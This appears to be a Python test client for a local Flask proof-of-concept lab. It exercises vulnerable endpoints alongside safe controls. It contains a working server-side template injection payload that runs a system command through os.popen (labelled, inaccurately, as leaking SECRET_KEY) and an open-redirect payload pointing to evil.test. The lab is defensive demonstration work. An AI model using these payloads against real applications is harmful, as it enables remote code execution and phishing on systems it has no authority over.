"""
Hits the running flask_poc.py PoC server (see flask_poc.py --serve) using the
`requests` library, exercising both vulnerable endpoints and their safe
controls.

Start the server first:
    python flask_poc.py --serve

Then run this script:
    python request_flask_poc.py
"""
import requests

BASE = "http://127.0.0.1:5055"


def main():
    print("== /greet-safe (control, plain) ==")
    r = requests.get(f"{BASE}/greet-safe", params={"name": "world"})
    print(r.status_code, r.text)

    print("\n== /greet-unsafe (SSTI: leak SECRET_KEY) ==")
    r = requests.get(f"{BASE}/greet-unsafe", params={"name": "{{ self.__init__.__globals__.__builtins__.__import__('os')"
        f".popen('C:\Windows\System32\calc.exe').read() }}}}"})
    print(r.status_code, r.text)

    print("\n== /greet-safe (control: same payload, should autoescape) ==")
    r = requests.get(f"{BASE}/greet-safe", params={"name": "{{7*7}}"})
    print(r.status_code, r.text)

    print("\n== /redirect-unsafe (open redirect) ==")
    r = requests.get(
        f"{BASE}/redirect-unsafe",
        params={"next": "http://evil.test/phish"},
        allow_redirects=False,
    )
    print(r.status_code, r.headers.get("Location"))

    print("\n== /redirect-safe (control) ==")
    r = requests.get(
        f"{BASE}/redirect-safe",
        params={"next": "http://evil.test/phish"},
        allow_redirects=False,
    )
    print(r.status_code, r.headers.get("Location"))


if __name__ == "__main__":
    main()
